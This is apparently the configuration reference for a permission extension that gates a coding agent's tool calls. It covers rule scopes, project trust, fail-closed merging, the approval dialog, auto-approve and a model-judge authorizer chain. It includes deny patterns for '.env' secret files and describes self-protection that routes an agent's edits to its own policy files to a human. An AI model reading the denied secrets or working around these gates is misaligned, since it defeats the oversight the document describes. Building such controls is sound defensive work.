# Configuration Reference

## Config File Locations

One unified config file per scope, each with an optional machine-local file beside it:

| Scope         | Path                                                                                             |
| ------------- | ------------------------------------------------------------------------------------------------ |
| Global        | `~/.pi/agent/extensions/pi-permission-system/config.json` (respects `PI_CODING_AGENT_DIR`)       |
| Global local  | `~/.pi/agent/extensions/pi-permission-system/config.local.json` (respects `PI_CODING_AGENT_DIR`) |
| Project       | `<cwd>/.pi/extensions/pi-permission-system/config.json`                                          |
| Project local | `<cwd>/.pi/extensions/pi-permission-system/config.local.json`                                    |

Each file overrides the ones above it; per-agent frontmatter overrides all four.
The two local files are described under [Machine-local files](#machine-local-files).

**Project config requires project trust.**
The project files and the project-agent scope (both permission policy and runtime config such as `authorizerChain`) are loaded only when Pi reports the project as trusted (`ctx.isProjectTrusted()`).
In an untrusted directory, only global (and global-agent) config applies, so an untrusted repository cannot loosen your global policy; the extension surfaces a loud warning plus a `project_trust.skipped` review-log entry when it skips a project scope.
Grant project trust (or configure `defaultProjectTrust`) to load the project's config; a trust grant reloads project policy on the next `resources_discover` reload.
See [migration/0644-project-trust-gating.md](migration/0644-project-trust-gating.md).

> **Coming from OpenCode?**
> This extension's permission model was inspired by OpenCode's.
> See [OpenCode Compatibility](opencode-compatibility.md) for shared concepts, divergences, and a porting guide.

<!-- -->

> **Tip:** All `~/.pi/agent` paths shown in this document are defaults.
> If the `PI_CODING_AGENT_DIR` environment variable is set, Pi uses that directory instead.

### Machine-local files

A `config.local.json` takes the same keys as a `config.json` and is validated the same way.
It is for policy and settings that belong to you and this machine rather than to everyone who shares the `config.json`: a personal `allow` for one project, or a debug switch.
The `/permission-system:settings` modal saves its settings to the global `config.local.json`, and a rule you [save from the permission prompt](#saving-a-rule-from-the-prompt) goes to the global or the project `config.local.json`; no `config.json` is ever written by the extension, and you can write either local file by hand.

The project `config.local.json` sits inside the repository, so add it to the repository's `.gitignore`:

```text
.pi/extensions/pi-permission-system/config.local.json
```

To share a rule from it, move the rule into the project `config.json`.

Each local file is its own scope: a rule from one is reported with a rule origin naming the scope `global-local` or `project-local` and the file itself, and a `commandEffects` declaration in it is attributed `declared-global-local` or `declared-project-local`.

## Merge Precedence

**Precedence order (later wins):**

1. Global config file
2. Global local config file
3. Project config file
4. Project local config file
5. Global agent frontmatter
6. Project agent frontmatter

Each scope's `permission` rules are placed after every earlier scope's, and the last matching rule wins.
So a later scope's catch-all overrides an earlier scope's specific patterns on the same surface, and a pattern both scopes define takes the later scope's action.
A string value is shorthand for `{ "*": action }` here too: a global `bash: "allow"` still covers `ls` under a project `bash: { "rm *": "deny" }`.
Within one scope the file's own order decides, so write a catch-all before its exceptions.

The universal `permission["*"]` is the exception: it is not a rule but the fallback for a check no rule matches, and the last scope that sets it decides.
Its value is a single action; a pattern map under `"*"` is rejected, since no pattern would ever be matched against it.
An agent's `"*": "deny"` therefore does not override a global `bash: { "git *": "allow" }`.
To lock an agent out of a surface the global config grants, give the agent that surface's catch-all:

```yaml
---
name: locked
permission:
  "*": deny # any check no rule matches
  bash:
    "*": deny # overrides the global bash patterns too
---
```

A surface whose every pattern resolves to `deny` is withheld from the agent entirely.

Scalar fields (`debugLog`, `permissionReviewLog`, `doublePressToConfirm`, `projectSaveSummary`, `forwardingTimeoutMs`, `promptTimeoutMs`, `promptMaxRows`, `promptFieldMaxWidth`) use simple replacement.
`permissionDialogKeys` replaces the whole map rather than merging entry by entry, so the map that was validated is the map that applies.
`promptNotifications` likewise replaces the whole list, so a project `[]` turns off a global list.

**Invalid higher-precedence scope fails closed.**
If a scope above the global config file (either local file, the project config, global agent frontmatter, or project agent frontmatter) is present but fails to load or validate, it no longer contributes an empty scope that silently inherits the lower scope's rules.
For an agent definition file, that means a frontmatter that is not valid YAML, one that opens with `---` and never closes, or a malformed `permission:` block (see [Frontmatter Format](#frontmatter-format)).
Instead the effective policy is floored so nothing resolves more permissively than `ask`: every `allow` (including one inherited from a lower scope) is clamped to `ask`, while `deny` and `ask` are unchanged.
So a global `bash: allow` cannot remain effective behind a project scope that was meant to deny bash but contains a typo — bash prompts until the invalid config is fixed.
A validation warning plus a distinct fail-closed notice are emitted, and a fix + reload restores the intended policy.
An invalid **global** `config.json` does not trigger the clamp — it is the lowest precedence, so nothing more permissive is inherited when it fails.
An invalid global `config.local.json` does, since the global `config.json` sits beneath it.
Each validation warning leads with the path of the file it was found in.
This clamp is deny-preserving and applied at composition; a floored `ask` escalates like any other, so [auto-approve](#auto-approve) still answers it when it covers the ask.

## Full Example

```jsonc
{
  "$schema": "https://raw.githubusercontent.com/gotgenes/pi-packages/main/packages/pi-permission-system/schemas/permissions.schema.json",

  // Runtime knobs
  "debugLog": false,
  "permissionReviewLog": true,
  "doublePressToConfirm": true,
  "projectSaveSummary": true,
  "forwardingTimeoutMs": 600000,
  // "promptTimeoutMs": 60000, // opt-in: deny a prompt nobody answers (unset = no timer)
  "piInfrastructureReadPaths": [],

  // Non-bash tools that carry shell semantics
  "shellTools": {
    "exec_command": { "commandArgument": "cmd", "workdirArgument": "workdir" }
  },

  // What your own bash commands do to the paths they are given
  "commandEffects": {
    "git": { "subcommands": { "log": "read", "status": "read" } }
  },

  // Ordered names of registered live-authority chain links (empty = none)
  "authorizerChain": [],

  // Flat permission policy
  "permission": {
    "*": "ask",                              // universal fallback
    "path": {
      "*": "allow",
      "*.env": "deny",
      "*.env.*": "deny",
      "*.env.example": "allow"
    },
    "read": "allow",
    "write": "deny",
    "edit": "deny",
    "bash": {
      "git *": "ask",
      "git status": "allow",
      "npm *": { "action": "deny", "reason": "Use pnpm instead" }
    },
    "mcp": { "mcp_status": "allow" },
    "skill": { "*": "ask" },
    "external_directory": "ask"
  }
}
```

> **Note:** Trailing commas are **not** supported.
> If parsing fails, the extension falls back to `ask` for all categories.

## Runtime Knobs

| Key                         | Default  | Description                                                                                                                                                                                                                                           |
| --------------------------- | -------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `debugLog`                  | `false`  | Enables verbose diagnostic logging to `logs/pi-permission-system-debug.jsonl`                                                                                                                                                                         |
| `permissionReviewLog`       | `true`   | Enables the permission request/denial review log at `logs/pi-permission-system-permission-review.jsonl`. Records bash command strings, masked only where a name binds the secret — see [Log file sensitivity](#log-file-sensitivity)                  |
| `doublePressToConfirm`      | `true`   | Requires a confirming second press of a decision hotkey in the inline TUI dialog (see below). TUI sessions only; set to `false` for single-press.                                                                                                     |
| `permissionDialogKeys`      | —        | Remaps the inline TUI dialog's decision hotkeys (see below). One printable character per decision; omitted decisions keep `y` / `s` / `b` / `n` / `r`, and the edit and save rows keep `e` / `p`.                                                     |
| `projectSaveSummary`        | `true`   | Shows the summary before a rule saved from the prompt is written into this project's `config.local.json` (see [Saving a rule from the prompt](#saving-a-rule-from-the-prompt)). A global save always shows it.                                        |
| `promptNotifications`       | `[]`     | Terminal notifications to emit when the inline TUI dialog opens: `"bell"`, `"osc9"`, `"osc777"` (see below). Empty for none.                                                                                                                          |
| `forwardingTimeoutMs`       | `600000` | How long a subagent waits for the parent session to answer a forwarded permission request, in milliseconds. A child whose parent is not draining its inbox gives up in ~2 s regardless, whether that parent runs in this process or its own.          |
| `promptTimeoutMs`           | —        | How long a permission prompt, once shown, waits for an answer before it is dismissed and the request denied, in milliseconds. Unset (the default) means no timer. See [Unanswered prompts](#unanswered-prompts).                                      |
| `promptMaxRows`             | `24`     | Max rows a permission prompt renders before eliding its evidence. The request's own facts are never elided by this budget; `Ctrl+O` expands the prompt to the complete request.                                                                       |
| `promptFieldMaxWidth`       | `400`    | Max characters of any one field shown in a permission prompt. This is what bounds a single long field (a here-string command, say) that would otherwise fill the prompt through wrapping.                                                             |
| `reviewLogFieldMaxWidth`    | `1000`   | Max characters of any one value written to the review log. A longer value is stored shortened, marked with an ellipsis. Raise it to keep longer values; this is a length bound, not redaction.                                                        |
| `toolInputPreviewMaxLength` | —        | **Deprecated and ignored.** Superseded by `promptMaxRows` / `promptFieldMaxWidth`. Still accepted so an existing config is not rejected, but the value no longer applies; setting it logs a warning.                                                  |
| `toolTextSummaryMaxLength`  | —        | **Deprecated and ignored.** Superseded by `promptMaxRows` / `promptFieldMaxWidth`. Still accepted so an existing config is not rejected, but the value no longer applies; setting it logs a warning.                                                  |
| `yoloMode`                  | —        | **No longer read.** Replaced by [auto-approve](#auto-approve), which is set per session with `--auto-approve` or `/permission-system:auto-approve`, never in a file. Still accepted so an existing config is not rejected; setting it logs a warning. |
| `piInfrastructureReadPaths` | `[]`     | Extra directories to auto-allow for reads, bypassing the `external_directory` gate. Supports `~`/`$HOME`/`${HOME}` expansion and wildcard patterns (`*`, `?`).                                                                                        |
| `authorizerChain`           | `[]`     | Ordered names of registered live-authority chain links to consult before the terminal authorizer (see [Authorizer chain](#authorizer-chain--case-by-case-decision-links)).                                                                            |

Every array field (`promptNotifications`, `piInfrastructureReadPaths`, `authorizerChain`, and a `commandEffects` entry's `effects` and `unlessOption` lists) accepts at most 1,000 entries.
A longer list makes the file invalid, so it is rejected like any other invalid value (see [Merge Precedence](#merge-precedence) for how an invalid scope fails closed).

Both logs write to `~/.pi/agent/extensions/pi-permission-system/logs/`.
No debug output is printed to the terminal.

The `/permission-system:settings` modal and `/permission-system:settings reset` save `permissionReviewLog`, `debugLog`, `doublePressToConfirm`, and `projectSaveSummary` to the global [`config.local.json`](#machine-local-files), never to a `config.json`; `/permission-system:settings path` names both global files.
A toggle saves only the setting it changed, and `reset` saves all four defaults.
The project files are read after the global local file, so a setting a trusted project also sets keeps the project's value after a toggle.
The modal's first row, "Auto-approve (this session)", is not a knob: it turns [auto-approve](#auto-approve) on or off for this session and writes nothing.
The save edits the file in place: your rules, comments, and every other key are kept, and a knob the file does not yet set is added at the top.
Adding a knob can re-indent a file written on a single line, or an entry that shares a line with the opening `{`; a comment on the `{` line ends up after the last added knob.
When the existing file fails to parse or validate, the save is refused with a notice naming the file and each problem, and the file is left untouched; fix it by hand, then toggle again.
The saved file is written atomically and is readable by its owner only (mode `0600`).
A symbolic link at the file's path is refused rather than replaced, since the write would swap the link for a regular file and leave the file it points to unchanged.
After the write the file is read back, and if it does not read back clean the original is restored and the save reported as failed.

### Inline permission dialog (TUI)

In an interactive **TUI** session, an `ask` decision opens an inline keybind dialog with one-key shortcuts:

| Key | Action                                                            |
| --- | ----------------------------------------------------------------- |
| `y` | Approve once                                                      |
| `s` | Approve for this session, in the direction the gate proved        |
| `b` | Approve for this session in **both** directions (see below)       |
| `n` | Deny                                                              |
| `r` | Deny with a reason (opens an inline editor; a reason is required) |
| `e` | Edit the proposed pattern before choosing (see below)             |
| `p` | Save as a rule… (see below)                                       |

`b` appears only for an ask whose paths all prove the same direction — a read or a write, but not both.
`e` and `p` appear only for an ask with a session suggestion, and `p` never for an ask forwarded from a subagent.
See [session-approvals.md](session-approvals.md#grant-direction) for what the two widths grant.

Arrow keys / `j`/`k` move the highlight, `enter` confirms the highlighted option, and `esc` denies.
With `doublePressToConfirm` enabled (the default), a hotkey **arms** its action and shows a `Press y again to approve.` hint; press the same key again to commit.
Set `doublePressToConfirm` to `false` to commit on the first press.
`e` and `p` open a step rather than decide, so they act on the first press either way.

#### Editing the pattern

`e` opens the proposed pattern in Pi's line editor, one grant at a time: `Pattern 1 of 2 (path_read):` above the pattern, with the cursor at its end.
A directory approval is two grants (the directory and its contents), and a bash chain is one per command.
`enter` keeps the text and moves to the next grant; emptying a pattern drops its grant, though at least one must remain; `esc` goes back with the proposal unchanged.
The surface is shown and cannot be changed.
The session option (`s`, and `b` where offered) then grants the patterns as you left them, and its label names them; so does a save.
A config `deny` still outranks a widened session pattern ([session-approvals.md](session-approvals.md)).

#### Saving a rule from the prompt

`p` opens **Save as a rule…**, which lists where the proposed pattern (as edited) can be saved:

```text
Save "git push *" as:
▶ Allow in this project
  Allow everywhere
  Deny in this project
  Deny everywhere
```

The project rows appear only in a trusted project.
A project rule goes to `<cwd>/.pi/extensions/pi-permission-system/config.local.json` and a global one to `~/.pi/agent/extensions/pi-permission-system/config.local.json` ([Machine-local files](#machine-local-files)); a `config.json` is never written.
Only the human at this session's own prompt can save: an ask forwarded from a subagent, a judge's verdict, and an auto-approval are never saved.

Before writing, a summary shows each exact rule, the scope, and the file, and marks a pattern the file already holds with another action as a replacement (`allow  bash  git push *  (replaces deny)`); `enter` saves and `esc` goes back to the prompt.
A global save always shows it; set `projectSaveSummary` to `false` to save a project rule as soon as you choose it.
The rule is written as the last entry of its surface in that file, so it has the final say there, and it decides the next matching call.
The current call is then allowed once (an allow rule) or denied (a deny rule), and a notice names the file and how to share the rule: move it into that scope's `config.json`, by hand or by asking the agent.

The write follows the same rules as the settings modal's: an invalid file or a symbolic link is refused, the edit keeps your comments and other keys, and a file that does not read back is restored.
A save that does not land shows the prompt again with the reason at its top, so you can choose again.
After a failed **deny** save, the prompt shown again offers only the choices that deny (`n`, `r`, and saving again), so a call you chose to deny cannot be approved by mistake.
Each save writes a `permission_rule.saved` or `permission_rule.save_failed` entry to the review log, naming the request, the scope, each rule, the file, and the outcome.

In a non-TUI session the same choices appear in the `select` prompt: **Edit pattern** asks about each grant (keep it, type a new pattern with the current one shown as the placeholder, or drop it), **Save as a rule…** lists the rows plus **Back**, and the summary offers **Save to `<file>`** or **Back**.

#### Remapping the hotkeys

Set `permissionDialogKeys` to bind any decision to a different key:

```jsonc
{
  "permissionDialogKeys": {
    "approve": "1",
    "approveSession": "2",
    "approveSessionBoth": "3",
    "deny": "4",
    "denyWithReason": "5"
  }
}
```

The map also accepts `editPattern` and `saveRule`; those seven names are the only keys it accepts, and each is optional — a decision you do not name keeps its default letter.
`e` and `p` give way to a remap: when one of the five decisions, or the other of these two rows, takes either letter, that row keeps no hotkey and is reached with the arrow keys, and your remap stands.

This exists for input method editors.
While an IME is composing — Chinese Pinyin or Wubi, Japanese, Korean — a letter keypress is consumed by the candidate buffer and never reaches the terminal, so `y` and `n` do nothing and the dialog looks frozen.
The usual way out of a candidate popup is `esc`, which *does* reach the terminal and which this dialog reads as a denial, so a call you meant to approve gets refused.
Digits are unaffected on essentially every layout, which is why `1`–`5` is the mapping to reach for.

Each value is a **single printable character**: a lowercase letter, a digit, or a symbol.
Three things are refused:

- `j` and `k`, which move the dialog's highlight — a decision bound to one would never fire.
- An uppercase letter.
  Pi lowercases a key identifier, so `"Y"` would answer to a lowercase `y` rather than to the keystroke you asked for.
- A character two decisions would share, including one a decision you did **not** remap already holds.
  Trading two decisions' keys is fine (`{"approve": "n", "deny": "y"}`), because neither keeps the other's.

A refused entry is a warning, never a policy event: that decision keeps its default letter, the rest of the map still applies, and your permission rules are untouched.
Named keys (`f1`, `pageUp`) and modifier combinations (`ctrl+g`) are not accepted.

One collision no check can see: if you rebind Pi's own `app.tools.expand` to a printable character that is also a dialog binding, expansion wins — the dialog offers that action first, before it maps a decision key.

Pi's tool-expansion binding (`app.tools.expand`, `Ctrl+O` by default) stays live while the dialog is open.
It expands both the prompt itself — to the complete request, unbounded by `promptMaxRows` and `promptFieldMaxWidth` — and the host's pending tool call, so one keystroke shows you everything before you decide.
It only toggles the display — it never resolves, commits, or arms the pending decision.
Because it is offered ahead of the decision keys, a printable rebinding of it shadows a `permissionDialogKeys` entry that names the same character.
While you are typing a denial reason it is not intercepted, so a rebound printable key still reaches the reason editor.

The reason editor is Pi's own line editor, so it behaves like the chat input: pasting works, as do cursor movement, word and line deletion, the kill ring, and undo.
The reason is a single line — a pasted line break becomes a space, and a long reason scrolls sideways rather than growing the dialog.
`enter` submits it, and `esc` (or `Ctrl+C`) returns to the decision list without denying.

#### Terminal notifications

An ask stops the agent mid-turn, so a session in a background tab or pane can sit waiting without anything telling you.
Set `promptNotifications` to have the dialog signal the terminal as it opens:

```jsonc
{
  "promptNotifications": ["bell", "osc777"]
}
```

| Channel    | Writes                                           |
| ---------- | ------------------------------------------------ |
| `"bell"`   | BEL, the terminal bell                           |
| `"osc9"`   | an OSC 9 desktop notification (`ESC ] 9 ;`)      |
| `"osc777"` | an OSC 777 desktop notification (`ESC ] 777 ;`)  |

The bell is the widest-supported signal: terminals and multiplexers already route it to a sound, a badge, or pane attention (tmux `monitor-bell`, for one).
The two OSC forms raise a desktop notification in terminals that implement them; which one yours supports is in its documentation, and listing both is harmless, since a terminal ignores an OSC it does not know.

Channels are written in the order listed.
The list is empty by default, so nothing is emitted until you set it; an unknown channel name is a validation error like any other malformed field.
The notification names the session and what is being asked, so it tells you which pane to go to.
Its title is `pi — <session name>`, or `pi — <directory name>` for a session without a name.
Its body is the dialog title followed by the tool (or, for an ask that is not a tool call, the gate surface) and the requesting agent when there is one:

| Ask                                         | `osc777` title       | `osc777` body                                  |
| ------------------------------------------- | -------------------- | ---------------------------------------------- |
| local `bash` ask in session `refactor-auth` | `pi — refactor-auth` | `Permission Required: bash`                    |
| `read` forwarded from subagent `scout`      | `pi — refactor-auth` | `Permission Required (Subagent): read (scout)` |

OSC 9 has a single text field, so `osc9` writes the title ahead of the body: `pi — refactor-auth: Permission Required: bash`.
The notification carries labels only, never the command, path, MCP target, or skill being decided, so nothing the request holds lands in your notification history.

The signal fires once per prompt, when the prompt is actually shown.
A second ask that waits behind an open dialog signals when its own turn comes, and a forwarded subagent ask signals in the parent session that shows it.
An ask decided without a dialog (by a rule, a session approval, or an authorizer link) emits nothing.
Only interactive TUI sessions signal; outside interactive mode Pi routes stdout away from the terminal, so there is nothing to ring.

Independently of `promptNotifications`, the dialog declares itself a wait on a permission decision.
On Pi 1.5.0 or later, Pi then reports the session as blocked through OSC 7501 program status while the dialog is shown, and restores the previous status when it closes.
A terminal or multiplexer that displays program status (cmux, for one) shows the session as waiting on you rather than working, with nothing to configure.
The status message is the dialog title (`Permission Required`, or `Permission Required (Subagent)` for a forwarded ask), so it names no request value either.
Pi writes the status only to a terminal that answers its OSC 7501 support query (or when `PI_PROGRAM_STATUS=1` forces it on).
Pi 1.1 through 1.4 keep reporting `working` while the dialog waits, and Pi 1.0 reports no program status at all.

Inside tmux, prefer `"bell"`: tmux passes a BEL through to its own bell handling, but drops OSC notifications unless passthrough is enabled.

To run a program instead (Herdr, `cmux notify`, a push to your phone), write a small extension on the `permissions:ui_prompt` and `permissions:decision` broadcasts; see the [recipe](cross-extension-api.md#recipe-bridging-a-prompt-to-an-external-notifier).

### Unanswered prompts

By default a permission prompt waits until someone answers it.
For a run you leave unattended, set `promptTimeoutMs` so a prompt nobody answers is denied instead of holding the agent indefinitely:

```jsonc
{
  "promptTimeoutMs": 60000
}
```

When the window expires, the prompt is dismissed and the request is **denied**; the timeout never approves anything.
The agent is told that nobody answered the approval prompt within the window, not that you refused it, so it can try another approach or carry on with other work.
The review log records the decision as `decidedBy: { "kind": "unanswered", "timeoutMs": 60000 }`, and the `permissions:decision` broadcast reports `prompt_unanswered`.

The clock starts when a prompt is shown, not when the request is raised.
A request waiting behind another open prompt gets its own full window once it is shown, so several unanswered requests take about one window each.
In the inline TUI dialog, the hint row names the window while it runs, and pressing any key stops the clock: once you start answering (moving the highlight, typing a denial reason), the dialog waits for you to finish.
The `select` fallback outside TUI mode has no keystroke to watch, so its window runs until you finish answering or it expires, and it spans the follow-up dialogs too: a window that expires while the grant-scope choice or the denial-reason input is open discards the half-made answer and denies the request as unanswered.

A request forwarded from a subagent is shown in the parent session, so the **parent's** `promptTimeoutMs` applies to it, and the subagent receives the same unanswered denial.
The subagent separately stops waiting after `forwardingTimeoutMs`; keep `promptTimeoutMs` below it, or the subagent can give up while the parent's prompt is still open.

### What a prompt shows

The prompt renders one fact per line, with the requesting agent (and, for a forwarded subagent ask, its session), the tool, the gate surface, the matched rule, the decision-relevant value, and — for a wrapper such as `xargs` — the command that will actually run.
Those facts are always present: a budget may shorten a long one, never drop it.
A fact the line above already states is not repeated — a bash ask shows `tool : bash` without a second `surface : bash` line, and a path ask's `path :` line names the surface itself.

Everything else is evidence — the full command a gated sub-command came from, the working directory a path escaped, the tool-input preview — and it is what gives way when the render does not fit.
A shortened field or a dropped entry is marked with an ellipsis, and `Ctrl+O` shows the complete request.
Raise `promptMaxRows` to see more evidence inline; raise `promptFieldMaxWidth` to see more of a long command.

Non-TUI contexts render the same facts under the same budget, without the colour or the expansion.

Non-TUI contexts (RPC / frontend-driven sessions) keep the single-select prompt and are unaffected by `doublePressToConfirm`.

### `piInfrastructureReadPaths` patterns

Each entry is either a plain directory prefix or a wildcard pattern.
Plain entries match any path that starts with the given directory (after `~`/`$HOME`/`${HOME}` expansion).
Wildcard entries use `*` (any characters, including `/`) and `?` (exactly one character).
`*` and `**` are equivalent — both cross directory boundaries.

Example — allow reads from a Homebrew-managed Pi install at any version:

```jsonc
{
  "piInfrastructureReadPaths": [
    "/opt/homebrew/**/@earendil-works/pi-coding-agent/**"
  ]
}
```

### `shellTools` — gating aliased shell tools

The native `bash` tool goes through the full bash enforcement stack: command decomposition, wrapper flooring, path and external-directory token gates, and `bash:` rules.
Some extensions replace `bash` with a differently-named tool — for example [`@howaboua/pi-codex-conversion`](https://github.com/IgorWarzocha/howaboua-pi-stuff) registers `exec_command`, which carries the shell command in a `cmd` argument and an optional working directory in `workdir`.
Without a hint, the permission system cannot tell that such a tool is really a shell, so it gates it as a generic extension tool and the bash rules never apply.

`shellTools` records that hint, and an aliased tool is then gated at full parity with native `bash` — command decomposition, wrapper flooring, path and external-directory token gates, and `bash:` rules — with the invoked tool name preserved in the review log.
Each key is a tool name; its value maps the tool's input arguments (the keys of the tool call's `arguments` object):

```jsonc
{
  "shellTools": {
    "exec_command": { "commandArgument": "cmd", "workdirArgument": "workdir" }
  }
}
```

| Field             | Required | Description                                                               |
| ----------------- | -------- | ------------------------------------------------------------------------- |
| `commandArgument` | yes      | The tool's input argument holding the shell command string (e.g. `cmd`).  |
| `workdirArgument` | no       | The tool's input argument holding the working directory (e.g. `workdir`). |

When `workdirArgument` is set, the tool's working directory is the base the command's relative paths resolve against, and the working directory itself is gated by `external_directory` when it falls outside the session's working directory.

Merge semantics: `shellTools` **shallow-merges by tool name** across global → project.
A project entry overrides a specific tool's mapping on a key collision but never drops a global entry — so adding a project-scoped alias cannot silently remove enforcement for a tool the global config already covers.
To change a specific tool's mapping, set that tool's key at the project scope (the alias object is replaced wholesale, not deep-merged).

`shellTools` only ever *tightens* enforcement and is inert when the named tool is not registered in the current session.
Opting a project out of a shell-aliasing extension is a package-disable concern, not a `shellTools` edit.

### Authorizer chain — case-by-case decision links

The deterministic policy above decides `allow` / `deny` / `ask` for every request.
When a request lands on `ask`, the **authorizer chain** decides who answers it.
By default that is you (an interactive prompt), the subagent-forwarding path, or a headless deny.
A downstream extension can register a **link** — a reviewer that sees the `ask` and returns `allow`, `deny` (with an optional teaching reason), or `defer` to the next link — and the chain ends at the default terminal that always decides.
The canonical use case is a light model judge that reviews asks case by case (e.g. auto-denying an errant typo-path with a corrective reason).

`authorizerChain` is the ordered list of link names to consult, ahead of the terminal:

```jsonc
{
  "authorizerChain": ["model-judge"]
}
```

Three invariants govern the chain:

1. **Config order wins, never registration order.**
   The order in `authorizerChain` — not the order extensions happen to register in — fixes the security-relevant chain order.
2. **A missing link is skipped fail-safe, and you are told.**
   A name with no registered link is skipped; the `ask` still reaches the terminal.
   Absence of a judge means *more* prompting, never less.
   Because you asked for that judge and did not get it, the skip also raises a warning naming the link — once per session per name, beside the per-ask review record.
   Three things leave the identical absence, so the warning names the likeliest and admits the others: the extension providing the link is not loaded in this session (a subagent child's `excludedExtensionPackages` does this), it failed to load, or it declined to register because it has no configuration of its own.
3. **Registration alone grants no authority.**
   Installing a judge extension gives it nothing; a link decides nothing until you name it here (opt-in activation).

The chain owner caps every link with a **bounded-delegation checkpoint**: a link's `allow` on an excluded surface *family* (`external_directory` or `path`, including each family's directional members) is downgraded to `defer`, so a buggy or over-eager judge can never approve access outside your policy.
Deny and defer are never capped.
The excluded surface is the **gate** surface the rule fired on, not the tool name displayed in the prompt — so a `write` blocked by a `path` rule is capped.
This holds for an ask forwarded up from a subagent exactly as it does for a local one.
See [migration/0635-forwarded-ask-delegation-envelope.md](migration/0635-forwarded-ask-delegation-envelope.md).

One exception is granted per ask, never per family: the **nothing-on-disk license**.
A bash command's `external_directory` ask carries it when the command reads verbatim (it parses without error recovery, so an extglob such as `@(etc|var)` does not, and holds no backslash-newline) and every path the ask flags is a whole word spelled as the absolute path it names (bounded by an unescaped space, tab, newline, or operator, no relative spelling, no `.` or `..` segment, no glob, brace, `$` expansion, command substitution, or escape), names nothing on disk below the filesystem root (the root itself does not qualify), and is not a proven write (an output redirect, or a `commandEffects` writer).
That is the shape of a token that only looks like a path, such as the spreadsheet cell in `officecli set data.xlsx /Sheet1/B1`.
A link's `allow` on a licensed ask is honored, and the review log records `authorizer_allow_licensed` naming the link; one flagged path that exists, or sits under an existing directory, withholds the license from the whole ask.
A tool's ask (`write`, `edit`, an extension tool) never carries it, and the `path` family takes no license.
See [migration/0882-nothing-on-disk-delegation-license.md](migration/0882-nothing-on-disk-delegation-license.md).

When a **subagent** raises the ask, the chain runs one hop up.
The subagent forwards the request to the session serving it, and that session resolves it against its own rules and then runs *its* chain over the same evidence — so your configured links do review a subagent's asks, in the session you are watching.
The subagent itself resolves no links (an extension cannot register one in a child session at all), and records `authorizer_chain_delegated` in the review log to say so.

These review-log records make the chain observable, all keyed by the ask's `requestId`:

| Record                               | Meaning                                                                                                                                                |
| ------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------ |
| `authorizer_chain_resolved`          | the links consulted on this ask, recorded before they run — a link that defers otherwise leaves no trace                                               |
| `authorizer_chain_delegated`         | the ask came from a relaying subagent node; the named links were deliberately not run here                                                             |
| `authorizer_chain_unregistered_link` | a configured name had no registered link — a real misconfiguration; the ask still reaches the terminal, and the first skip of that name also warns you |
| `authorizer_allow_licensed`          | a link's `allow` on an `external_directory` ask was honored because the ask carried the nothing-on-disk license; names the `link` and the `license`    |
| `authorizer_allow_refused`           | a link's `allow` on a [self-protected](#self-protection) ask was turned into `defer`; names the `link` and the `selfProtection`                        |
| `authorizer_link_vacant`             | a link was registered on a relaying node, which runs no chain — accepted and recorded, never consulted                                                 |
| `authorizer_units_allowed`           | a link allowed part of a bash chain (`allow_units`); names the `link`, the `allowedUnits`, and the `remainingUnits` the ask continued with             |

Extension authors: register a link from a `permissions:ready` handler via `getPermissionsService(sessionId).registerAuthorizer(name, authorize)`, taking `sessionId` from that event's payload; the callback receives the ask details and a narrow, session-scoped `PermissionQuery` (`checkPermission` / `getToolPermission`) so it can consult the deterministic engine at gate parity.
The details' `accessIntent` carries the gate surface the rule fired on and, on a licensed bash `external_directory` ask, `delegationLicense: "nothing-on-disk"`; a link that allows only what the checkpoint will honor can read it before calling a model.
On a [self-protected](#self-protection) ask it carries `selfProtection` (`"policy-file"`, `"forwarding-tree"`, or `"relaxed-launch"`), and the checkpoint defers any `allow` the link returns.
The callback returns `{ kind: "allow" }`, `{ kind: "deny", reason? }`, `{ kind: "defer" }`, or, for a bash chain, `{ kind: "allow_units", units }`: it names the asking units it accepts by their `accessIntent.askingUnits[].command` text, and the ask continues to the next link and the prompt with only the rest, so the prompt and its session option name what is still undecided.
Naming every asking unit allows the call; naming none defers.
Registration returns a disposer, and only one link may hold a given name.
Register in every session without branching: a session that relays its asks accepts the link and records `authorizer_link_vacant` rather than refusing it.
For a complete working example, see [`@gotgenes/pi-permission-model-judge`](https://github.com/gotgenes/pi-packages/tree/main/packages/pi-permission-model-judge): it registers a `model-judge` link on `permissions:ready` that reviews `external_directory` asks and auto-denies mistyped paths with a corrective reason.

### Auto-approve

Auto-approve allows an `ask` instead of prompting for it, after every configured [authorizer link](#authorizer-chain--case-by-case-decision-links) has deferred.
A `deny` still denies: a rule's `deny` decides before anything is asked, and a link's `deny` stands because the links run first.
It is set for one session, in memory, and never read from or written to a file.

Two things turn it on:

- the `--auto-approve` launch flag, which covers this session's own asks and every ask its subagents forward to it;
- the `/permission-system:auto-approve` command, or the "Auto-approve (this session)" row of the `/permission-system:settings` modal.

Pi reads the word after a flag as the flag's value when it does not start with `-`, so `pi --auto-approve "fix the bug"` swallows the prompt.
Write the flag alone, after the prompt (`pi "fix the bug" --auto-approve`), or before another option (`pi --auto-approve -p "fix the bug"`).

The command takes a scope:

| Command                                                              | Effect                                              |
| -------------------------------------------------------------------- | --------------------------------------------------- |
| `/permission-system:auto-approve on`                                 | this session's own asks and every forwarded ask     |
| `/permission-system:auto-approve on own`                             | only asks this session's own tools raise            |
| `/permission-system:auto-approve on forwarded`                       | only asks a subagent forwards here                  |
| `/permission-system:auto-approve on agent <name>`                    | only asks the named subagent forwards here          |
| `/permission-system:auto-approve off [own\|forwarded\|agent <name>]` | turn one scope off, or every scope (the flag's too) |
| `/permission-system:auto-approve status`                             | say which scopes are on and what set each           |

So "this reviewer agent runs unattended, my own session prompts" is `on agent reviewer`, and "I am unattended, but my subagents' asks still reach me" is `on own`.
The status bar shows `auto-approve` while any scope is on.

A subagent's asks are answered by the session serving it, so set auto-approve there; a subagent's own setting does not apply while it relays its asks, and the command warns when you set it in such a session.
A session without a UI (`pi -p`, RPC) serves its subagents while auto-approve covers forwarded asks, so `pi -p --auto-approve` answers them.

The review log records an auto-approved ask as `permission_request.waiting` then `permission_request.approved`, with `decidedBy: { "kind": "auto_approve", "setter": "flag" | "command", "scope": "own" | "forwarded" | "agent" }`; the `permissions:decision` event reports `resolution: "auto_approved"`, the same `setter`, and the origin of the rule that asked.
A served ask appears in the serving session's log as `forwarded_permission.prompted` then `forwarded_permission.approved` with the same `decidedBy`.

Auto-approve never answers a [self-protected](#self-protection) ask: an agent's edit to this extension's policy files reaches a human, or with none reachable is denied, and the review log records `auto_approve_refused`.

